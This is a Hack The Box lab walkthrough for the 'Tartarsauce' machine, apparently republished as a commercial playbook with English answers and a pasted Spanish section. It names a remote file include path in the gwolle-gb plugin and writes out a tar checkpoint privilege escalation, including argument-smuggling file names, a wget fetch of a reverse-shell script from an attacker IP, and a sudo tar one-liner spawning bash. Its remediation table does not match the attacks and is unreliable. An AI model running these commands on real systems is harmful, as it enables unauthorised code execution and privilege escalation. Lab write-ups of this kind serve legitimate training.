# ⚡ SecLabs Playbook: Tartarsauce

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Tartarsauce** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Tartarsauce` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on TartarSauce?

* **Observed Evidence / Output:** 1

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path on the webserver to the blog?

* **Observed Evidence / Output:** /webservices/wp

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What WordPress plugin shows it's version as 2.3.10?

* **Observed Evidence / Output:** gwolle-gb

> **Assessment Query / Target Milestone:** What is the actual version of gwolle-gb running on TartarSauce?

* **Observed Evidence / Output:** 1.5.3

> **Assessment Query / Target Milestone:** What is relative path of the PHP file that has a remote file include vulnerability in this version of gwolle-gb?

* **Observed Evidence / Output:** /webservices/wp/wp-content/plugins/gwolle-gb/frontend/captcha/ajaxresponse.php

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What user is the webserver running as on TartarSauce?

* **Observed Evidence / Output:** www-data

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What is the full path to the binary that www-data can run as the onuma user on TartarSauce?

* **Observed Evidence / Output:** /bin/tar

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the flag in `tar` that specifies how many bytes to process before running some action?

* **Observed Evidence / Output:** —checkpoint

![step_09.png](./images/step_09.png)

**Submit the flag located in the onuma user's home directory.**

* **Observed Evidence / Output:** 70345b57df16f8adc9b46ffe6dcbddca

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

> 
> 
> 
> ### 1️⃣ Preparar el entorno
> 
> ```bash
> bash
> CopiarEditar
> cd /dev/shm; mkdir tar; cd tar
> 
> ```
> 
> 📌 **Explicación**:
> 
> - Se usa `/dev/shm` porque es un directorio **temporal y en memoria**, a menudo with privileges of escritura para todos.
> - Crea y entra al directorio `tar` dentro de `/dev/shm`.
> 
> ---
> 
> ### 2️⃣ Crear archivos de configuración para `tar`
> 
> ```bash
> bash
> CopiarEditar
> echo > '--checkpoint=1'
> echo > '--checkpoint-action=exec=sh shell.sh'
> 
> ```
> 
> 📌 **Explicación**:
> 
> - Se crean **archivos falsos** llamados:
>     - `-checkpoint=1`
>     - `-checkpoint-action=exec=sh shell.sh`
> 
> ⚠️ Truco:
> 
> Cuando `tar` vea esos archivos, interpretará sus **nombres como argumentos válidos**.
> 
> Esto es un abuso del comportamiento de `tar` to execute comandos maliciosos.
> 
> ---
> 
> ### 3️⃣ Descargar el script malicioso
> 
> ```bash
> bash
> CopiarEditar
> wget http://10.10.14.15/shell.sh
> 
> ```
> 
> 📌 **Explicación**:
> 
> - Descarga un script (`shell.sh`) desde tu máquina atacante.
> - Este script debe contener una **reverse shell** o algo que te dé acceso como `onuma`.
> 
> ---
> 
> ### 4️⃣ Ejecutar `tar` con `sudo` como onuma
> 
> ```bash
> bash
> CopiarEditar
> sudo -u onuma /bin/tar cf archive.tar *
> 
> ```
> 
> 📌 **Explicación**:
> 
> - Ejecuta `tar` como el usuario `onuma`.
> - El comando `tar cf archive.tar *` está empacando todos los archivos en `archive.tar`.
> 
> 💥 Lo importante:
> 
> Mientras empaqueta, detecta los archivos llamados `--checkpoint=1` y `--checkpoint-action=exec=sh shell.sh`, y **ejecuta el comando `sh shell.sh` como onuma**.
> 

sudo -u onuma tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** What is the full path to the Bash script that runs every five minutes on a Systemd timer?

* **Observed Evidence / Output:** /usr/sbin/backuperer

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

`backuperer` **creates a Tar archive with a copy of the web root before waiting 30 seconds to continue. What is the full path of the directories that the Tar archive is saved to?**

* **Observed Evidence / Output:** /var/tmp

![step_15.png](./images/step_15.png)

**When root unpacks a Tar archive, are permissions settings (including SetUID) maintained?**

* **Observed Evidence / Output:** yes

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** d62c47e3da58a1fbddea73313b3355b5

![step_16.png](./images/step_16.png)

![step_17.png](./images/step_17.png)

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

[https://www.youtube.com/watch?v=9MeBiP637ZA](https://www.youtube.com/watch?v=9MeBiP637ZA)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Enforce RSA key generation with minimum 3072-bit modulus or migrate to Ed25519 elliptic curve keys. | `openssl rsa -in /etc/ssl/private/service.key -text -noout | grep -E 'Private-Key: \([0-9]+ bit\)'` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
